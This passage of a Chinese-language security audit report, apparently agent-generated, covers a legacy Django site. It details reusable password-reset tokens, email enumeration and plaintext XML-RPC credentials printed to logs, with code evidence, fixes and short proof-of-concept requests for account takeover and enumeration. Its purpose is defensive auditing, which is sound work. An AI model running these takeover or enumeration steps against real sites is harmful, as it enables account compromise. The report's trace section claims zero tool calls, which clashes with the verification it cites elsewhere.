验证记录: `http_probe 证据日志：/account/register/ALREADY_ACTIVATED/ 与 /account/password/reset/ALREADY_ACTIVATED/ → 403`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-004 · 密码重置/注册激活令牌无过期且使用后不失效，可反复利用 `[medium]`

- 类别: `authentication` · CWE: `CWE-287` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需获得一条曾经发出过的密码重置/注册链接（旧邮件、浏览器历史、日志、邮件泄露、备份）

**问题描述**

注册激活与密码重置复用同一个 Register.activation_key（ASVS V2.3.1）：(1) 模型虽有 updated 字段，但全仓库无任何过期时间判断，key 永不过期；(2) password_reset 在 SetPasswordForm 保存成功后直接返回 PASSWORD_RESET_DONE，不删除也不置位 activation_key（app/account/views.py:217-221），同一链接可反复重置密码；(3) 只有激活流程才把 key 置为常量 ACTIVATED（models.py:383），因此已完成密码重置的 key 仍长期有效。

- **输入来源 (source)**: URL 路径中的 key 参数与 Register.activation_key（无过期、无一次性失效）
- **危险点 (sink)**: app/account/views.py:217-221 password_reset() 成功分支不失效 key；app/account/models.py:395 模型无过期校验
- **影响 (impact)**: 曾发出的链接被他人获取后可无限期、反复地重置该账户密码，永久接管账户；注册激活链接同样可被反复利用。
- **修复建议**: 为令牌增加时间戳并校验有效期（与邮件里 expiration_days=3 保持一致）；重置成功后立即失效（把 activation_key 置为已用或删除记录，改用独立 PasswordResetToken 模型）；保证一次性使用。

**代码证据**

`app/account/views.py:205`

```python
    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)

    try:
        user = User.objects.get(email=register.email)
    except User.DoesNotExist:
        return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email)

    form = build_form (SetPasswordForm, request, user=user)

    if form.is_valid():
        form.clean_new_password2()
        form.save()

        return {'PASSWORD_RESET_DONE':True,}
```

`app/account/models.py:389`

```python
class Register(models.Model):
    ''' 存放注册用户的Email和验证Key '''

    ACTIVATED = u"ALREADY_ACTIVATED"

    email = models.EmailField("邮件",blank=True,unique=True)
    activation_key = models.CharField('激活Key', max_length=40)
    updated = models.DateTimeField("最后修改", auto_now=True)
```

`app/account/models.py:374`

```python
        if SHA1_RE.search(activation_key):
            try:
                profile = self.get(activation_key=activation_key)
            except self.model.DoesNotExist:
                return False

            new_user = User.objects.create_user(username, email, password)
            new_user.is_active = True
            new_user.save()
            profile.activation_key = self.model.ACTIVATED
            profile.save()
            return new_user
        return False
```

**漏洞验证 PoC**

1) 缺失失效逻辑的证据：search 在 app/account/*.py 中对 expire|expiration|timedelta 无任何匹配；app/account/views.py:217-221 的 form.is_valid() 分支只执行 form.clean_new_password2() 与 form.save()，随后直接 return {'PASSWORD_RESET_DONE':True}，未修改 register 记录。
2) 可复现步骤：
   - 攻击者获得一条历史重置链接 http://<target>/account/password/reset/<KEY>/
   - GET 该 URL → 呈现新密码表单（SetPasswordForm 无需旧密码）
   - POST new_password1=Attacker123&new_password2=Attacker123 → 返回重置完成
   - 再次 GET 同一 URL → key 仍存在，表单可重复使用
   - 用新密码登录 → 接管账户

**验证效果**（⚠️ 部分验证，方法: 代码审查（search 全局搜索 expire/expiration 无匹配 + read_file 验证 password_reset 成功分支）+ http_probe 确认校验路径）

search app/account/*.py 无任何 expiry/timedelta 逻辑；app/account/views.py:217-221 的 form.is_valid() 分支只执行 form.clean_new_password2() 与 form.save() 后直接 return {'PASSWORD_RESET_DONE':True}，未修改 register.activation_key。运行侧实测 GET /account/password/reset/ALREADY_ACTIVATED/ → 403 `<h1>错误的 Key ： ALREADY_ACTIVATED </h1>`，证明校验只用 key 存在性；未实际执行重置（需 POST 写操作，工具不允许）。

验证记录: `search 结果：app/account/*.py 对 expire|timedelta|updated 无匹配`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-005 · 密码重置/注册申请响应区分“邮箱是否存在”，可用于账户枚举 `[medium]`

- 类别: `authentication` · CWE: `CWE-287` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名即可），需向两个端点做 POST

**问题描述**

密码重置申请与注册申请对“邮箱是否存在”返回明显不同的页面，可用于账户枚举（ASVS V2.5.3）：app/account/views.py:176-180 对不存在的 Email 返回 NOT_EXIST_EMAIL + '该 Email 还未注册用户 ！'；存在时返回 EMAIL_SENT。同一模式也出现在 request_register（:71-83，'不要使用同一个 Email 重复申请注册！' / '该用户已经成功加入 YLinux ！'）。两处模板分别渲染 `此邮件未被注册：` 与 `重置密码链接已经发送到邮件：`，结果完全可区分。

- **输入来源 (source)**: POST 参数 email（/account/password/reset/ 与 /account/register/）
- **危险点 (sink)**: app/account/views.py:176-196 password_reset_request() 与 :71-91 request_register() 的差异化响应分支
- **影响 (impact)**: 攻击者可枚举站内已注册用户邮箱（为后续撞库、定向钓鱼、配合 20 bit 密钥爆破重置提供目标）；同时泄露“某邮箱已注册”这一隐私信息。
- **修复建议**: 无论邮箱是否存在都返回同一通用提示（如“如果该邮箱已注册，重置链接已发送”）；统一响应时间以防时序侧信道；不要将内部业务原因（已注册/未注册/重复申请）展示给用户。

**代码证据**

`app/account/views.py:173`

```python
    if form.is_valid():
        email = form.cleaned_data['email']

        try:
            user = User.objects.get(email=email)
        except User.DoesNotExist:
            return {'NOT_EXIST_EMAIL':True, 'email':email,
                    'REASON':'该 Email 还未注册用户 ！'}

        try:
            register = Register.objects.get(email=email)
            register.reset_activation_key()
            register.save()
        except Register.DoesNotExist:
            register=Register.objects.create_profile(email)

        # 发送邮件
        subject = u'YLinux.org 重置密码邮件'
        message = u"尊敬的 %s ，应您的要求，重置密码 URL 是， http://ylinux.org/account/password/reset/%s" % (email, register.activation_key)
        user.email_user (subject = subject,
             message = message, 
             from_email=settings.DEFAULT_FROM_EMAIL)

        return {'EMAIL_SENT':True, 'email':email}
```

`templates/account/password_reset_request.html:5`

```python
{% if NOT_EXIST_EMAIL %}
<h2> 此邮件未被注册： {{ email }}</h2>
<p>原因： {{ REASON }}</p>
<p>如有疑问请联系管理员： ylinux.admin@gmail.com</p>
{% endif %}

{% if EMAIL_SENT %}
<h2> 重置密码链接已经发送到邮件： {{ email }} </h2>
{% endif %}
```

`app/account/views.py:71`

```python
        try:
            register = Register.objects.get(email=email)
            return {'ALREADY_USED_EMAIL':True, 'email':email,
                    'REASON':'不要使用同一个 Email 重复申请注册！'}
        except Register.DoesNotExist:
            pass

        try:
            user = User.objects.get(email=email)
            return {'ALREADY_USED_EMAIL':True, 'email':email,
                    'REASON':'该用户已经成功加入 YLinux ！'}
        except User.DoesNotExist:
            pass
```

**漏洞验证 PoC**

1) 枚举已注册邮箱：
```
POST /account/password/reset/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```
- 邮箱存在：响应包含 `<h2> 重置密码链接已经发送到邮件： victim@example.com </h2>`（EMAIL_SENT）
- 邮箱不存在：响应包含 `<h2> 此邮件未被注册： victim@example.com </h2>` + `该 Email 还未注册用户 ！`（NOT_EXIST_EMAIL）
2) 同样可通过 POST /account/register/ 区分“已申请未激活”与“已是正式用户”，泄露更多帐号状态信息。
3) 两分支模板文案不同，易于自动化判断。

**验证效果**（⚠️ 部分验证，方法: 代码审查（views + 模板双端确认双分支文案）+ http_probe 确认两个枚举入口表单可达）

已确认 app/account/views.py:178-180 返回 NOT_EXIST_EMAIL 分支、:196 返回 EMAIL_SENT 分支，且 templates/account/password_reset_request.html:5-13 将两者渲染为不同文案（“此邮件未被注册：” vs “重置密码链接已经发送到邮件：”）；request_register 同样分三支（ALREADY_USED_EMAIL 两种 REASON 与 EMAIL_SENT）。运行侧 GET /account/password/reset/ 与 /account/register/ 均返回 HTTP 200 并呈现 email 输入表单。因需 POST 才能触发分支判断（工具不允许写请求），未执行实际枚举。

验证记录: `http_probe 证据：GET /account/password/reset/ -> 200（表单可达），GET /account/register/ -> 200（表单可达）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-008 · XML-RPC 凭据明文传输，且 XMLRPC_DEBUG=True 将含明文口令的请求体 print 入服务端日志 `[medium]`

- 类别: `authentication` · CWE: `CWE-798` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需使用 XML-RPC 接口（任何能调用的客户端），且生产配置保留 XMLRPC_DEBUG=True

**问题描述**

凭据以明文传输与记录（ASVS V2.4.4）：(1) lib/ylinux_xmlrpc.py 每个方法都把 username/password 作为普通 XML-RPC 参数传入（has_auth(user, passwd)、metaWeblog 的 user/passwd），无 HTTPS 强制（站点为明文 HTTP）；(2) settings.py:162 设置 XMLRPC_DEBUG=True，lib/django_xmlrpc/views.py:82-83 在 DEBUG 下 `print request.raw_post_data`，每次 XML-RPC 调用的完整请求体（含明文口令）都会被打印到 Apache/FastCGI 错误日志；:88-89 还会把响应体打印入日志。

- **输入来源 (source)**: XML-RPC 请求体（user / passwd 参数）
- **危险点 (sink)**: lib/django_xmlrpc/views.py:82-83 `print request.raw_post_data`（XMLRPC_DEBUG=True 生效）+ lib/ylinux_xmlrpc.py:39-45 has_auth()
- **影响 (impact)**: 明文口令会落入 Web 服务器错误日志（运维/其他租户可读，且常被日志采集与备份系统搬运），导致凭据泄露与账户接管；即使不靠日志，明文 HTTP 上的 XML-RPC 凭据也可被同网络嗅探。
- **修复建议**: 关闭 XMLRPC_DEBUG 或改为不输出请求体的日志并对敏感参数脱敏；XML-RPC 强制 HTTPS；改用 HMAC 签名或短期 token 认证，避免每次调用重复发送口令。

**代码证据**

`lib/django_xmlrpc/views.py:81`

```python
    if request.method == "POST":
        if DEBUG:
            print request.raw_post_data
        try:
            response = HttpResponse(content_type='text/xml')
            response.write(
                xmlrpcdispatcher._marshaled_dispatch(request.raw_post_data))
            if DEBUG:
                print response
            return response
```

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`settings.py:161`

```python
# XML-RPC Public interface for YLinux
XMLRPC_DEBUG=True
```

`lib/django_xmlrpc/views.py:58`

```python
# We create a local DEBUG variable from the data in settings.
DEBUG = hasattr(settings, 'XMLRPC_DEBUG') and settings.XMLRPC_DEBUG
```

**漏洞验证 PoC**

1) 代码证据：settings.py:162 `XMLRPC_DEBUG=True`；lib/django_xmlrpc/views.py:59 `DEBUG = hasattr(settings,'XMLRPC_DEBUG') and settings.XMLRPC_DEBUG`；:82-83 `if DEBUG: print request.raw_post_data`。
2) 实际发起一次带凭据的 XML-RPC 调用（演示用，未执行）：
```
POST /xmlrpc/ HTTP/1.1
Content-Type: text/xml

<?xml version="1.0"?><methodCall><methodName>metaWeblog.getRecentPosts</methodName>
<params><param><value><int>1</int></value></param>
<param><value><string>alice</string></value></param>
<param><value><string>PlainTextPass</string></value></param>
<param><value><int>5</int></value></param></params></methodCall>
```
3) 结果：响应 200 XML；同时在 FastCGI/Apache 错误日志中出现整包 `<string>PlainTextPass</string>` 明文。
4) 同样地，URL 拼接的用户名/密码也存在于客户端脚本 scripts/ylinux-client.py 的命令行参数（-u/-p）中，易入 shell history。

**验证效果**（⚠️ 部分验证，方法: 代码审查（settings + django_xmlrpc/views.py 的 print 分支 + ylinux_xmlrpc 的参数设计）+ http_probe 确认 /xmlrpc/ 端点对外可达）

已确认 settings.py:162 `XMLRPC_DEBUG=True`、lib/django_xmlrpc/views.py:59 将其读为模块级 DEBUG（import 时求值，故始终为 True）、:82-83 在 POST 分支无条件 `print request.raw_post_data`。运行侧 GET /xmlrpc/ 返回 HTTP 200 并展示 XML-RPC Service 方法清单页。未实际发送含口令的 POST（工具不允许写请求），也未读取服务器日志。

验证记录: `http_probe 证据：GET /xmlrpc/ -> 200（端点可达）；settings.py:162 与 lib/django_xmlrpc/views.py:82-83 静态证据`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

- **F-001 注册/密码重置 URL 中的 key 未转义反射进 HTML（反射型 XSS）**（xss，复核: — 未复核）: 复核环节未覆盖该发现
- **F-002 密码存储使用单轮 SHA1 + 5 位弱盐（random.random），无任何慢哈希**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-003 激活/密码重置密钥使用非安全 PRNG（random.random）+20 bit 盐派生**（crypto，复核: — 未复核）: 复核环节未覆盖该发现
- **F-004 密码重置/注册激活令牌无过期且使用后不失效，可反复利用**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-005 密码重置/注册申请响应区分“邮箱是否存在”，可用于账户枚举**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-006 XML-RPC 接口只验证登录不验证权限，任意用户可调用 delete_all_topic 删除全站主题**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-007 登录/AJAX 登录接口无速率限制或账户锁定，可无限次在线爆破口令**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-008 XML-RPC 凭据明文传输，且 XMLRPC_DEBUG=True 将含明文口令的请求体 print 入服务端日志**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-009 wiki.editPostAJAX 缺少所有权校验，任意登录用户可修改任意帖子（IDOR）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-010 /lab/* 调试视图全部无认证，匿名可触发全表 Post 重写与任意文件上传**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-011 全站未启用 CSRF 中间件，且删除/运维端点均为 GET 可触发（含 reboot 命令执行）**（csrf，复核: — 未复核）: 复核环节未覆盖该发现
- **F-012 附件查看/下载端点无认证，且 /ymedia/ 上传目录开启 show_indexes，可匿名下载全站附件与主题正文**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-013 目录级访问控制 has_access() 仅在写路径调用，阅读路径全部绕过受限目录隔离**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-014 附件上传：文件名未消毒、无类型限制、上传目录与静态资源同源且可列目录（/lab/uploadsf 还无认证）**（file_handling，复核: — 未复核）: 复核环节未覆盖该发现
- **F-015 高危运维接口（reboot/群发邮件/全表刷新）仅用普通内容域权限 delete_catalog 保护，且 GET 可触发**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-016 会话 Cookie 未加 HttpOnly、也未配置 Secure，XSS 可直接窃取会话 ID 接管账户**（misconfiguration，复核: — 未复核）: 复核环节未覆盖该发现

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish；并可用 http_probe 做非破坏性 GET/HEAD）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

（Agent 未提供覆盖声明）

**未决问题（分析 Agent）**

（无）

## 7. 过程可追溯性

- 分析端工具调用统计: 无
- 分析端读取的文件数: 0
- 动态探测次数: 0

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

